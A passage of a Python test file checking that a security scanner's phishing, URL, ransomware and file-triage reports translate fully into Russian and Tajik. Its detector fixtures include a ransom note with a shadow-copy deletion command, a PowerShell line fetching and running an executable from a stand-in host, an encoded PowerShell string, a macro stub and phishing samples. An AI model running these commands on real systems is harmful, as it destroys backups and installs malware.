"""Engine texts in Russian and Tajik.

The detection engines write their findings, check details, explanations and messages in English.
The browser translates them with te() in frontend/js/i18n.js, using frontend/js/i18n-engine.js
(sentences and templates such as "Brand '{brand}' used outside its official domains"). The
JavaScript is not run here, so this file keeps a Python copy of the same matcher and checks that:

* every row has a Russian and a Tajik text with the same placeholders;
* the copy follows the rules written in i18n.js;
* every title, detail, check text and user-facing message in the engine sources has a row;
* real reports from every module read in Russian and Tajik with no English sentence left,
  except data (domains, file names, provider names) and quotes from the input.
"""
import ast
import asyncio
import io
import json
import random
import re
import zipfile
from pathlib import Path

import httpx
import numpy as np
import pytest
from PIL import Image, PngImagePlugin

from backend.services import deepfake_service, memguard, ransomware_service, text_service, url_service
from backend.services.file_triage import analyze_file_static
from backend.services.threat_intel import service as ti_service
from backend.services.threat_intel.cache import TTLCache
from backend.services.threat_intel.indicators import InvalidIndicator, normalize_indicator
from backend.services.threat_intel.providers import AbuseIPDBProvider, URLhausProvider, VirusTotalProvider
from tests.conftest import fake_ollama
from tests.test_deep_scan import _fake_fetch, _fake_rdap
from tests.test_file_triage import RANSOM_IMPORTS, build_pe, build_zip
from tests.test_threat_intel import (ABUSECH_KEY, ABUSEIPDB_KEY, IP_DE, VT_KEY, ExplodingProvider,
                                     abuseipdb_handler, ip_upstream)

ROOT = Path(__file__).resolve().parent.parent
JS = ROOT / "frontend" / "js"
I18N_JS = (JS / "i18n.js").read_text(encoding="utf-8")
APP_JS = (JS / "app.js").read_text(encoding="utf-8")


def _rows(name: str, var: str) -> list[list[str]]:
    body = (JS / name).read_text(encoding="utf-8").split(f"window.{var} = [", 1)[1].rsplit("];", 1)[0]
    return json.loads(f"[{body}]")


UI_ROWS = _rows("i18n-data.js", "CS_I18N_ENTRIES")
ENGINE_ROWS = _rows("i18n-engine.js", "CS_I18N_ENGINE")
LANGS = ("ru", "tg")


# ── Python copy of te() / tev() from frontend/js/i18n.js ──────────────────────
def norm(text) -> str:
    return " ".join(str(text).split())


HOLDER = re.compile(r"\{(\w+)\}")
LETTERS = re.compile(r"[A-Za-z]")
NESTED = {"title", "detail", "reason", "severity", "status", "verdict", "label", "type", "technique", "kind", "note",
          "mode", "risk", "cap", "error", "check", "key", "value", "feature", "scope", "notes", "compiled", "agreement",
          "present", "description", "review", "family"}
LISTS = {"titles": "; ", "parts": "; ", "skipped": "; ", "reasons": "; ", "errors": "; ", "problems": "; ",
         "checks": ", ", "scripts": ", ", "hints": ", ", "matched": ", ", "categories": ", ", "counts": ", ",
         "tricks": ", ", "procedures": ", "}
CONJ = {"providers": (" and ", {"ru": " и ", "tg": " ва "}), "vars": (" or ", {"ru": " или ", "tg": " ё "})}
NUMBER = "([0-9][0-9.,]*(?:, [0-9][0-9.,]*)*)"
NUMERIC = {"n", "m", "count", "total", "rows", "high", "medium", "low", "known", "pct", "score", "family_score", "e",
           "flagged", "grounded", "unverified", "dlls", "risky", "encrypted", "doubles", "nested", "urls", "bytes",
           "threshold", "windows", "code", "port", "size", "entropy", "mean", "p99"}
VALUE_RE = {"severity": "(high|medium|low|info)", "risk": "(high|medium|low|unknown)", "cap": "(high|medium|low)",
            "verdict": "(malicious|suspicious|harmless|unknown)", "label": "(URL|domain|IP address|file hash|indicator)",
            "mime": "([A-Za-z0-9_.+-]+/[A-Za-z0-9_.+-]+)"}
SENTENCE_END = re.compile("\\. (?=[A-Z0-9'\"“(\\[{])")
TOKEN = "(\\S+?)"
TOKENS = {"tld", "suffix", "ext", "domain", "registrable", "host", "ip", "token", "brand", "part", "address", "md5", "sha1",
          "sha256", "url", "rule", "var", "date", "machine", "subsystem", "dir", "reply", "sender", "detector", "container",
          "format", "flag", "shown", "real"}
PHRASE = "((?:(?!\\. [A-Z0-9'\"“(\\[{])[\\s\\S])+?)"
SENTENCES = {"evidence", "name", "observation", "review", "notes", "reason", "detail", "description", "error", "parts"}
MAX_DEPTH = 5
NESTED_ONLY_LETTERS = 6
MAX_CUTS = 60


def _templates():
    out = []
    for en, ru, tg in ENGINE_ROWS:
        key = norm(en)
        if not HOLDER.search(key):
            continue
        names, literals, source, last = [], [], "", 0
        for m in HOLDER.finditer(key):
            literals.append(key[last:m.start()])
            name = m.group(1)
            source += re.escape(key[last:m.start()]) + VALUE_RE.get(
                name, NUMBER if name in NUMERIC else TOKEN if name in TOKENS else r"([\s\S]+?)" if name in SENTENCES
                else PHRASE)
            names.append(m.group(1))
            last = m.end()
        literals.append(key[last:])
        source += re.escape(key[last:])
        literal = "".join(literals)
        out.append({"re": re.compile(source), "names": names, "out": {"ru": ru, "tg": tg}, "size": len(literal),
                    "longest": max(literals, key=len), "key": key,
                    "nested_only": len(re.findall(r"[A-Za-z]", literal)) < NESTED_ONLY_LETTERS})
    return sorted(out, key=lambda tpl: -tpl["size"])  # stable, like Array.prototype.sort


TEMPLATES = _templates()


class Translator:
    """engine() returns (text, untranslated parts, values copied unchanged). The text is what the browser shows."""

    def __init__(self, lang: str):
        self.lang = lang
        self.dict: dict[str, str] = {}
        for en, ru, tg in UI_ROWS + ENGINE_ROWS:
            self.dict.setdefault(norm(en), {"ru": ru, "tg": tg}[lang])
        self.memo: dict = {}

    def fill(self, name, raw, depth):
        if name in LISTS:
            seg = self.segment(raw, LISTS[name], False, depth)
            return seg if seg is not None else self.engine(raw, depth)
        if name in NESTED:
            return self.engine(raw, depth)
        if name in CONJ:
            word, local = CONJ[name]
            return local[self.lang].join(raw.split(word)), [], raw.split(word)
        return raw, [], [raw]

    def from_template(self, text, depth):
        for tpl in TEMPLATES:
            if (tpl["nested_only"] and not depth) or tpl["longest"] not in text:
                continue
            m = tpl["re"].fullmatch(text)
            if not m:
                continue
            values, missing, kept = {}, [], []
            for index, name in enumerate(tpl["names"]):
                if name not in values:
                    values[name], miss, keep = self.fill(name, m.group(index + 1), depth + 1)
                    missing += miss
                    kept += keep
            return HOLDER.sub(lambda h: values.get(h.group(1), h.group(0)), tpl["out"][self.lang]), missing, kept
        return None

    def match_piece(self, piece, depth):
        key = norm(piece)
        if key in self.dict:
            return self.dict[key], [], []
        return self.from_template(key, depth)

    def segment(self, text, sep, keep_dot, depth):
        if keep_dot:
            cuts = [(m.start() + 1, m.start() + 2) for m in SENTENCE_END.finditer(text)]
        else:
            cuts, i = [], text.find(sep)
            while i >= 0:
                cuts.append((i, i + len(sep)))
                i = text.find(sep, i + len(sep))
        if not cuts or len(cuts) > MAX_CUTS:
            return None
        piece_depth = depth if keep_dot else depth + 1
        best = {}
        for start in reversed([0] + [c[1] for c in cuts]):
            choice = None
            for end, nxt in [c for c in cuts if c[0] > start] + [(len(text), None)]:
                piece = text[start:end]
                done = self.match_piece(piece, depth if start == 0 and nxt is None else piece_depth)
                rest = best[nxt] if nxt is not None else {"score": 0, "count": 0, "parts": [], "missing": [], "kept": []}
                gap = 0 if nxt is None else nxt - end
                miss = sum(len(part) for part in done[1]) if done else len(piece)
                score, count = (len(piece) + gap - miss if done else 0) + rest["score"], rest["count"] + 1
                if choice is None or score > choice["score"] or (score == choice["score"] and count > choice["count"]):
                    choice = {"score": score, "count": count, "parts": [done[0] if done else piece] + rest["parts"],
                              "missing": (done[1] if done else [piece]) + rest["missing"],
                              "kept": (done[2] if done else []) + rest["kept"]}
            best[start] = choice
        top = best[0]
        if top["score"] <= 0:
            return None
        return (" " if keep_dot else sep).join(top["parts"]), top["missing"], top["kept"]

    def engine(self, text, depth=0):
        key = norm(text)
        if not LETTERS.search(key):
            return text, [], []
        memo_key = (depth > 0, key)
        if memo_key not in self.memo:
            out = (self.dict[key], [], []) if key in self.dict else None
            if out is None and depth < MAX_DEPTH:
                out = self.segment(key, ". ", True, depth)
                if out is None:
                    out = self.segment(key, "; ", False, depth)
            if out is None:
                out = self.from_template(key, depth)
            if out is None and depth < MAX_DEPTH:
                out = self.segment(key, ", ", False, depth)
            self.memo[memo_key] = out if out is not None else (text, [key], [])
        return self.memo[memo_key]

    def te(self, text):
        return self.engine(text)[0]

    def tev(self, text):
        key = norm(text)
        hit = self.from_template(key, 0) if LETTERS.search(key) else None
        return hit[0] if hit else text


TR = {lang: Translator(lang) for lang in LANGS}
ENGLISH_PHRASE = re.compile(r"\b[A-Za-z]{2,}[ ]+[A-Za-z]{2,}\b")


def _english_left(fragment: str, allowed) -> bool:
    """English prose, or a single word the tables translate (such as "Ransomware"), outside the allowed data."""
    for value in sorted(allowed, key=len, reverse=True):
        if value:
            fragment = fragment.replace(value, " ")
    words = " ".join(re.findall(r"[A-Za-z][A-Za-z'-]*", fragment))
    return bool(ENGLISH_PHRASE.search(fragment)) or (len(words) > 2 and words in ALL_KEYS)


def assert_reads_in_both_languages(texts, allowed=()):
    """Every text translates completely: English may remain only in values that are data (the allowed strings)."""
    problems = []
    for text in dict.fromkeys(t for t in texts if t):
        for lang in LANGS:
            out, missing, kept = TR[lang].engine(text)
            left = [part for part in missing + kept if _english_left(part, allowed)]
            if left:
                problems.append(f"[{lang}] {text!r}\n    -> {out!r}\n    English left: {left}")
    assert not problems, "\n".join(problems)


def report_texts(result: dict) -> list[str]:
    """The engine-written texts a report shows (evidence is checked separately)."""
    texts = [result.get("explanation"), result.get("message"), result.get("reason"), result.get("note")]
    for item in result.get("findings") or []:
        texts += [item.get("title"), item.get("detail")]
    for row in result.get("checks") or []:
        texts += [row.get("name"), row.get("detail")]
    corr = result.get("correlation") or {}
    texts += [corr.get("summary"), corr.get("agreement")]
    for item in corr.get("findings") or []:
        texts += [item.get("title"), item.get("detail")]
    texts += [p.get("error") for p in result.get("providers") or []]
    deep = result.get("deep_scan") or {}
    texts += [(deep.get("fetch") or {}).get("error"), (deep.get("rdap") or {}).get("error")]
    texts += [(result.get("file") or {}).get("detected_type"), (result.get("ml") or {}).get("scope")]
    for link in result.get("links") or []:
        texts += link.get("indicators") or []
    return [t for t in texts if isinstance(t, str) and t.strip()]


def evidence_of(result: dict) -> set[str]:
    items = list(result.get("findings") or []) + list((result.get("correlation") or {}).get("findings") or [])
    return {item["evidence"] for item in items if item.get("evidence")}


# ── The table ──────────────────────────────────────────────────────────────────
def test_engine_rows_have_russian_and_tajik_with_the_same_placeholders():
    assert len(ENGINE_ROWS) > 600 and len(TEMPLATES) > 180
    keys = [norm(en) for en, _, _ in ENGINE_ROWS]
    assert len(keys) == len(set(keys))
    for en, ru, tg in ENGINE_ROWS:
        assert ru.strip() and tg.strip(), en
        holders = set(HOLDER.findall(en))
        assert set(HOLDER.findall(ru)) == holders == set(HOLDER.findall(tg)), en
        assert "ў" not in tg.lower(), en  # an Uzbek letter; Tajik writes ӯ
    # Templates need words of their own; the few bare ones are only used inside other texts.
    assert {tpl["key"] for tpl in TEMPLATES if tpl["nested_only"]} == {
        "{title} ({severity})", "{title}: “{evidence}”", "{check} ({status}: {detail})", "{key}: {value}",
        "{observation} (frame {n})"}


def test_python_copy_follows_the_browser_translator():
    js_set = lambda name: set(re.findall(r"'(\w+)'", re.search(rf"const {name} = new Set\(\[(.*?)\]\);", I18N_JS, re.S).group(1)))
    assert js_set("NESTED") == NESTED
    lists = re.search(r"const LISTS = \{(.*?)\};", I18N_JS, re.S).group(1)
    assert dict(re.findall(r"(\w+): '([^']*)'", lists)) == LISTS
    conj = re.search(r"const CONJ = \{(.*?)\};", I18N_JS, re.S).group(1)
    assert set(re.findall(r"(\w+): \[", conj)) == set(CONJ)
    for name, (word, local) in CONJ.items():
        assert f"{name}: ['{word}', {{ ru: '{local['ru']}', tg: '{local['tg']}' }}]" in conj
    assert js_set("NUMERIC") == NUMERIC and js_set("SENTENCES") == SENTENCES and js_set("TOKENS") == TOKENS
    assert "const TOKEN = '(\\\\S+?)';" in I18N_JS and TOKEN == "(\\S+?)"
    phrase = re.search(r"const PHRASE = '(.*?)';", I18N_JS).group(1)
    assert re.sub(r"\\(.)", r"\1", phrase) == PHRASE  # undo the JavaScript string escapes
    assert f"const NUMBER = '{NUMBER.replace(chr(92), chr(92) * 2)}';" in I18N_JS
    values = re.search(r"const VALUE_RE = \{(.*?)\};", I18N_JS, re.S).group(1)
    assert dict(re.findall(r"(\w+): '([^']*)'", values)) == VALUE_RE
    assert "const SENTENCE_END = /\\. (?=[A-Z0-9'\"“(\\[{])/g;" in I18N_JS and SENTENCE_END.pattern == "\\. (?=[A-Z0-9'\"“(\\[{])"
    assert "matchPiece(piece, s === 0 && next === null ? depth : pieceDepth)" in I18N_JS
    assert f"const MAX_DEPTH = {MAX_DEPTH};" in I18N_JS
    assert f"(literal.match(/[A-Za-z]/g) || []).length < {NESTED_ONLY_LETTERS}" in I18N_JS
    assert f"cuts.length > {MAX_CUTS}" in I18N_JS
    assert ("if (out == null && depth < MAX_DEPTH) out = segment(key, '. ', true, depth) ?? segment(key, '; ', false, depth);\n"
            "  if (out == null) out = fromTemplate(key, depth);\n"
            "  if (out == null && depth < MAX_DEPTH) out = segment(key, ', ', false, depth);") in I18N_JS.replace("\r\n", "\n")
    assert ".sort((a, b) => b.size - a.size)" in I18N_JS and "if (DICT.ru.has(key)) continue;" in I18N_JS
    assert "const gap = next === null ? 0 : next - end;" in I18N_JS
    assert "const score = (done ? piece.length + gap - done.miss : 0) + rest.score" in I18N_JS
    assert "return top.score > 0 ?" in I18N_JS and "out = out ?? { text, miss: key.length };" in I18N_JS
    assert "score > choice.score || (score === choice.score && count > choice.count)" in I18N_JS


def test_values_stay_as_they_are_and_lists_are_translated_item_by_item():
    ru, tg = TR["ru"], TR["tg"]
    assert ru.te("Brand 'paypal' used outside its official domains") == "Бренд «paypal» используется вне своих официальных доменов"
    explanation = ("2 indicator(s) found for registered domain 'evil-shop.top': Brand 'paypal' used outside its official "
                   "domains (high); Higher-abuse top-level domain .top (medium). Heuristic score 6 (high ≥ 5, medium ≥ 2).")
    out = ru.te(explanation)
    assert out == ("Найдено индикаторов для зарегистрированного домена «evil-shop.top»: 2, в том числе Бренд «paypal» "
                   "используется вне своих официальных доменов (высокий); Домен верхнего уровня .top с повышенным уровнем "
                   "злоупотреблений (средний). Эвристическая оценка 6 (высокий ≥ 5, средний ≥ 2).")
    # Provider names joined with "and" keep their names; the conjunction is translated.
    summary = "VirusTotal and URLhaus (abuse.ch) report this domain as malicious (2 of 3 providers report malicious)."
    assert ru.te(summary).startswith("VirusTotal и URLhaus (abuse.ch): вердикт «вредоносный»")
    assert tg.te(summary).startswith("VirusTotal ва URLhaus (abuse.ch) ин нишондиҳандаро (домен)")
    # A quote from the message stays exactly as written, even with "; " inside it.
    text = ("2 indicator(s) found (high risk, score 6; high ≥ 6, medium ≥ 3): Request to enter or send credentials: "
            "“enter your password; now”; Urgency or time pressure: “immediately”.")
    assert "“enter your password; now”" in ru.te(text) and "“immediately”" in ru.te(text)
    assert not ru.engine(text)[1]
    # Bare templates such as "{title} ({severity})" never apply to a whole text on their own.
    assert ru.te("Totally unknown words (high)") == "Totally unknown words (high)"
    assert ru.te("Some sentence nobody wrote.") == "Some sentence nobody wrote."


def test_evidence_is_only_changed_by_templates():
    ru = TR["ru"]
    # A quote that happens to be a dictionary text is not replaced...
    assert ru.tev("Urgency or time pressure") == "Urgency or time pressure"
    assert ru.tev("immediately") == "immediately"
    # ...but evidence that the engine writes itself (scores, dates) is.
    assert ru.tev("registered 2026-11-13") == "зарегистрирован 2026-11-13"
    assert ru.tev("score 0.871 from 11/30 features (url only)") == "оценка 0.871 по 11 из 30 признаков (только URL)"
    assert ru.tev("extension .pdf / content: Windows PE executable (EXE)") == \
        "расширение .pdf / содержимое: Исполняемый файл Windows PE (EXE)"


# ── Every engine text in the sources has a row ─────────────────────────────────
ENGINE_FILES = [ROOT / "backend/services" / name for name in (
    "url_service.py", "text_service.py", "ransomware_service.py", "deepfake_service.py", "media_forensics.py",
    "memguard.py", "phishguard.py", "rdap.py", "safe_fetch.py", "analysis_utils.py", "url_intel.py")]
ENGINE_FILES += sorted((ROOT / "backend/services/file_triage").glob("*.py"))
ENGINE_FILES += sorted((ROOT / "backend/services/threat_intel").rglob("*.py"))
ENGINE_FILES += [ROOT / "backend/native.py", ROOT / "backend/ml/faces.py", ROOT / "backend/ml/textshield.py"]
ROUTER_FILES = sorted((ROOT / "backend/routers").glob("*.py"))
TEXT_NAMES = {"kind", "label", "detail", "reason", "message", "summary", "agreement", "note", "explanation", "title",
              "name", "ambiguity", "NOTE"}
TEXT_KEYS = {"detail", "note", "error", "reason", "summary", "message", "explanation", "persistence_error"}
MESSAGE_ERRORS = {"InvalidIndicator", "FetchRefused", "ProviderError", "ValueError", "RuntimeError"}
INTERNAL_ERROR_FILES = {"analysis_utils.py", "base.py", "__init__.py", "url_intel.py"}  # programming errors, not shown


def _shapes(node) -> list[str]:
    """The texts an expression can produce, with {} for parts known only at run time."""
    if isinstance(node, ast.Constant):
        return [node.value] if isinstance(node.value, str) else ["{}"]
    if isinstance(node, ast.JoinedStr):
        return ["".join(p.value if isinstance(p, ast.Constant) else "{}" for p in node.values)]
    if isinstance(node, ast.IfExp):
        return _shapes(node.body) + _shapes(node.orelse)
    if isinstance(node, ast.BoolOp):
        return [s for value in node.values for s in _shapes(value)]
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        return [a + b for a in _shapes(node.left) for b in _shapes(node.right)]
    return ["{}"]


def _source_texts(path: Path):
    """(line, expression) for every user-visible text an engine source writes."""
    tree = ast.parse(path.read_text(encoding="utf-8"))
    routers = path.parent.name == "routers"
    for func in [n for n in ast.walk(tree) if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef))]:
        if func.name.endswith("_reason") or func.name in {"_explanation", "_explain", "_heuristic_explanation"}:
            for node in ast.walk(func):
                if isinstance(node, ast.Return) and node.value is not None:
                    yield node.lineno, node.value
                if isinstance(node, ast.Dict):
                    yield from ((v.lineno, v) for v in node.values if isinstance(v, ast.Constant))
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            name = node.func.attr if isinstance(node.func, ast.Attribute) else getattr(node.func, "id", "")
            kw = {k.arg: k.value for k in node.keywords}
            if routers:
                if name == "HTTPException" and "detail" in kw:
                    yield node.lineno, kw["detail"]
                continue
            if name == "finding":
                yield from ((node.lineno, v) for v in node.args[1:2] + [kw.get("detail")] if v is not None)
            elif name == "check":
                yield from ((node.lineno, v) for v in node.args[1:2] + node.args[3:4] + [kw.get("detail")] if v is not None)
            elif name == "RuleGroup":
                yield from ((node.lineno, v) for v in node.args[1:2] + node.args[4:5])
            elif name in {"_r", "_t", "_failure"}:
                yield from ((node.lineno, v) for v in node.args[1:2])
            elif name in MESSAGE_ERRORS and node.args and path.name not in INTERNAL_ERROR_FILES:
                yield node.lineno, node.args[0]
            elif name == "result" and "error" in kw:
                yield node.lineno, kw["error"]
            elif name == "append" and isinstance(node.func.value, ast.Name) and \
                    node.func.value.id in {"parts", "notes", "problems", "reasons"}:
                yield node.lineno, node.args[0]
        elif routers:
            continue
        elif isinstance(node, ast.Dict):
            for key, value in zip(node.keys, node.values):
                if isinstance(key, ast.Constant) and key.value in TEXT_KEYS:
                    yield node.lineno, value
        elif isinstance(node, (ast.Assign, ast.AugAssign)):
            targets = node.targets if isinstance(node, ast.Assign) else [node.target]
            for target in targets:
                pairs = [(target, node.value)]
                if isinstance(target, ast.Tuple) and isinstance(node.value, ast.Tuple):
                    pairs = list(zip(target.elts, node.value.elts))
                for tgt, value in pairs:
                    if isinstance(tgt, ast.Name) and tgt.id in TEXT_NAMES:
                        yield node.lineno, value
                    elif isinstance(tgt, ast.Attribute) and tgt.attr in TEXT_KEYS:
                        yield node.lineno, value
                    elif isinstance(tgt, ast.Subscript) and isinstance(tgt.slice, ast.Constant) and tgt.slice.value in TEXT_KEYS:
                        yield node.lineno, value


ALL_KEYS = {norm(en) for en, _, _ in UI_ROWS + ENGINE_ROWS}
KEY_SHAPES = {HOLDER.sub("{}", key) for key in ALL_KEYS}
KEY_PATTERNS = [re.compile(re.escape(shape).replace(re.escape("{}"), r"[\s\S]+?")) for shape in KEY_SHAPES if "{}" in shape]


def _covered(shape: str, joined: bool = True) -> bool:
    shape = norm(shape)
    if joined:
        # Text that the code joins before or after this one ("{} Model review: {}") is checked where it is written.
        trimmed = re.sub(r"^\{\} (?=[A-Z(])", "", re.sub(r"\.\{\}$", ".", shape))
        if trimmed != shape and _covered(trimmed, False):
            return True
    if shape in ALL_KEYS or shape in KEY_SHAPES:
        return True
    if "{}" in shape:  # a value of the source text is one of the table's texts
        rx = re.compile(re.escape(shape).replace(re.escape("{}"), r"[\s\S]+?"))
        if any(rx.fullmatch(key) for key in ALL_KEYS | KEY_SHAPES):
            return True
    if any(pattern.fullmatch(shape) for pattern in KEY_PATTERNS):  # a template matches the source text
        return True
    sentences = re.split(r"(?<=[.)]) (?=[A-Z{(])", shape)
    return len(sentences) > 1 and all(_covered(s, joined) for s in sentences)


def test_every_text_written_by_the_engines_has_a_translation():
    missing, seen = [], 0
    for path in ENGINE_FILES + ROUTER_FILES:
        for line, expr in _source_texts(path):
            for shape in _shapes(expr):
                if " " not in norm(shape.replace("{}", "")) or not re.search(r"[A-Za-z]{3}", shape):
                    continue  # identifiers and pure values
                seen += 1
                if not _covered(shape):
                    missing.append(f"{path.relative_to(ROOT)}:{line}: {norm(shape)}")
    assert seen > 400, seen
    assert not missing, "\n".join(sorted(set(missing)))


# ── Real reports from every module ─────────────────────────────────────────────
URLS = [
    "http://paypal.com.secure-login.xyz/login?redirect=https://evil.example/next",
    "https://раураl.com/", "https://xn--80ak6aa92e.com/", "http://192.168.1.10/admin", "http://0xC0A80101/",
    "https://8.8.8.8/", "https://user@bank.example.com@evil.top/", "bit.ly/3abcd", "https://my-paypal-help.github.io/verify",
    "http://paypa1-verify-account-update-billing.com:8080/webscr/invoice.pdf.exe", "https://a.b.c.d.e.example.com/",
    "https://google.com/", "hxxps://evil[.]tk/", "https://example.com/%2525%2532%2525%2532%25/a",
    "https://apple.secure-update.com/", "https://example.com/download/tool.exe", "http:\\\\evil.com\\login",
    "https://12345678-shop.com/", "https://example.com/" + "a" * 160, "https://login.micr0soft.com/",
    "https://shop.example.org/?url=//www.paypal.com", "https://example.com/gui/domain/paypal.com",
]


def test_url_reports_read_in_russian_and_tajik(monkeypatch):
    texts, allowed = [], set()
    for url in URLS:
        result = asyncio.run(url_service.analyze_url(url, use_ai=False))
        texts += report_texts(result)
        allowed |= evidence_of(result) | set(result["url"]["query_parameters"])  # the URL's own parameter names
    # Deep scan: registration age, missing records, fetch errors.
    for rdap_result, page in (({"age_days": 5}, "<p>x</p>"), ({"status": "not_found"}, "<p>x</p>"), ({"age_days": 100}, "")):
        monkeypatch.setattr(url_service.safe_fetch, "fetch_page", _fake_fetch(page))
        monkeypatch.setattr(url_service.rdap, "lookup_domain", _fake_rdap(**rdap_result))
        result = asyncio.run(url_service.analyze_url("https://account-check.example.net/login", use_ai=False,
                                                     deep_scan_enabled=True))
        texts += report_texts(result)
    deep = {"fetch": {"error": "The site did not respond in time", "redirects": []},
            "rdap": {"status": "error", "error": "RDAP server did not respond in time"}}
    texts += [row["detail"] for row in url_service._deep_scan_checks(deep)]
    # AI review: the label is translated, the model's own words stay as written.
    monkeypatch.setattr(url_service, "analyze_text_with_ollama", fake_ollama({
        "is_phishing": True, "risk_level": "high", "explanation": "Looks like a fake bank login page.",
        "indicators": [{"name": "Bank brand in subdomain", "severity": "high", "evidence": "paypal.com"},
                       {"name": "Invented claim", "severity": "medium", "evidence": "nowhere-in-url"}]}))
    result = asyncio.run(url_service.analyze_url(URLS[0], use_ai=True))
    texts += report_texts(result)
    allowed |= evidence_of(result) | {"Looks like a fake bank login page.", "Bank brand in subdomain", "Invented claim"}
    assert_reads_in_both_languages(texts, allowed)
    ru = TR["ru"].te(result["explanation"])
    assert "Проверка моделью: Looks like a fake bank login page." in ru and "secure-login.xyz" in ru


EMAIL = """From: "PayPal Security" <service@paypa1-security.com>
Reply-To: <collector@another-domain.net>
Authentication-Results: mx.example.com; spf=fail smtp.mailfrom=paypa1-security.com; dkim=fail; dmarc=fail
Subject: Urgent: your account has been suspended

Dear customer,
Your account has been suspended due to unauthorized activity. Verify your account immediately by clicking the link
below and enter your password and card number. Payment of the processing fee is required within 24 hours.
Click here: http://paypal.com.secure-login.xyz/login and see https://docs.example.com/help
You have won a gift card! Please open the attached invoice and enable macros. Keep this confidential.
Change of bank details: please update the wire instructions. Are you available? I need you to do a quick task.
Срочно подтвердите аккаунт и введите пароль. PayPal and Microsoft support.
"""


def test_email_reports_read_in_russian_and_tajik(monkeypatch):
    texts, allowed = [], set()
    for message in (EMAIL, "Hi team, the meeting moved to 3 pm tomorrow. Thanks!",
                    "See https://example.com/docs for details about the release."):
        result = asyncio.run(text_service.analyze_text(message, use_ai=False))
        texts += report_texts(result)
        allowed |= {e[:60] for e in evidence_of(result)} | evidence_of(result)
    texts += report_texts(asyncio.run(text_service.analyze_text(EMAIL, use_ai=True)))  # AI unreachable: degraded
    monkeypatch.setattr(text_service, "analyze_text_with_ollama", fake_ollama({
        "is_phishing": True, "risk_level": "high", "explanation": "The message pushes the reader to click a link",
        "indicators": [{"name": "Pressure", "severity": "medium", "evidence": "immediately"},
                       {"name": "Made-up quote", "severity": "high", "evidence": "this text is not there"}]}))
    no_link = "Please act now and send me the code from the SMS immediately, it is urgent."
    result = asyncio.run(text_service.analyze_text(no_link, use_ai=True))
    texts += report_texts(result) + [result["ai_assessment"]["explanation"]]
    allowed |= evidence_of(result) | {"The message pushes the reader to click a link", "Made-up quote", "Pressure"}
    assert_reads_in_both_languages(texts, allowed)
    assert "(Примечание: в отправленном тексте нет URL" in TR["ru"].te(result["ai_assessment"]["explanation"])


NOTE = """All of your files have been encrypted! To decrypt your files you must pay 0.5 bitcoin.
vssadmin delete shadows /all /quiet
Contact us at decrypt@onionmail.org to restore your files. Visit abcdefghijklmnop.onion with Tor Browser.
Do not try to rename the encrypted files. We have downloaded 200 GB of your data and will publish your data on our leak site.
Your files now have the .locked extension. LockBit 3.0 and Conti affiliates."""


def test_ransomware_text_reports_read_in_russian_and_tajik(monkeypatch):
    texts, allowed = [], set()
    for text in (NOTE, "Quarterly report: sales increased by 4 percent.",
                 "During the incident the shadow copies were deleted; LockBit ransomware was named in the news."):
        result = asyncio.run(ransomware_service.analyze_ransomware(text))  # AI unreachable: degraded path
        texts += report_texts(result)
        allowed |= evidence_of(result)
    monkeypatch.setattr(ransomware_service, "analyze_text_with_ollama", fake_ollama({
        "is_ransomware": True, "risk_level": "high", "ransomware_family": "LockBit",
        "explanation": "A typical ransom note.",
        "indicators": [{"name": "Encryption claim", "severity": "high", "evidence": "All of your files have been encrypted"},
                       {"name": "Fake claim", "severity": "medium", "evidence": "this quote does not exist"}]}))
    result = asyncio.run(ransomware_service.analyze_ransomware(NOTE))
    texts += report_texts(result)
    allowed |= evidence_of(result) | {"A typical ransom note.", "Encryption claim", "Fake claim", "True", "False"}
    assert_reads_in_both_languages(texts, allowed)


def _ooxml_with_macros():
    return build_zip([("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"),
                      ("word/vbaProject.bin", b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64),
                      ("word/embeddings/oleObject1.bin", b"\x00" * 16)])


def _ole_with_macros():
    return (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64 + "_VBA_PROJECT_CUR".encode("utf-16-le") + b"\x00" * 8
            + b"Sub AutoOpen()\r\nSet s = CreateObject(\"WScript.Shell\")\r\n" + b"\x00" * 32)


FILE_SAMPLES = [
    (build_pe(imports=RANSOM_IMPORTS, timestamp=4_000_000_000, security_blob=b"\x30" * 32, sections=[
        (b".text", b"vssadmin.exe delete shadows /all /quiet\x00" + b"\x00" * 64, 0x60000020),
        (b"UPX0", random.Random(1).randbytes(4096), 0xE0000060)]), "invoice.pdf.exe"),
    (build_pe(timestamp=0), "report.pdf"),
    (build_pe(dll=True), "helper.dll"),
    (b"MZ" + b"\x00" * 200, "old.exe"),
    (build_zip([("invoice.pdf.exe", b"MZ" + b"\x00" * 100), ("photo.jpg", b"MZ" + b"\x00" * 100), ("inner.zip", b"PK"),
                ("readme.txt", b"hello"), ("secret.docx", b"x" * 40)], encrypted=("secret.docx",)), "bundle.zip"),
    (_ooxml_with_macros(), "letter.docx"),
    (_ole_with_macros(), "old-letter.doc"),
    ((NOTE + "\nSend to 1BoatSLRHtKNngkdXEeobR76b53LETtpyT\npowershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA\n"
      "https://pay.example.com/decrypt\n").encode(), "README_DECRYPT.txt"),
    (random.Random(2).randbytes(20000), "photo.jpg.locked"),
    (b"", "empty.bin"),
    (b"$env:TEMP\nInvoke-WebRequest http://x.example/a.exe -OutFile a.exe | IEX\nStart-Process a.exe\n", "update.ps1"),
    (b"plain words in a file", "invoice‮txt.exe"),
    (b"7z\xbc\xaf\x27\x1c" + b"\x00" * 64, "archive.7z"),
    (b"WANACRY!" + random.Random(3).randbytes(2048), "photo.jpg.WNCRY"),
    (b"just a note", "notes.txt"),
    (b"just a note", "Makefile"),
]


def test_file_triage_reports_read_in_russian_and_tajik():
    texts, allowed = [], set()
    for data, name in FILE_SAMPLES:
        result = analyze_file_static(data, name)
        texts += report_texts(result)
        allowed |= evidence_of(result) | {name}
        allowed |= {str((result.get("pe") or {}).get("parse_error") or "")} - {""}
        allowed |= {(result.get("pe") or {}).get("subsystem") or "", (result.get("pe") or {}).get("machine") or ""} - {""}
    assert_reads_in_both_languages(texts, allowed)
    ru = TR["ru"]
    note = analyze_file_static(FILE_SAMPLES[7][0], FILE_SAMPLES[7][1])
    assert "Статический анализ «README_DECRYPT.txt»" in ru.te(note["explanation"])
    for item in note["findings"]:  # quotes from the file are never rewritten
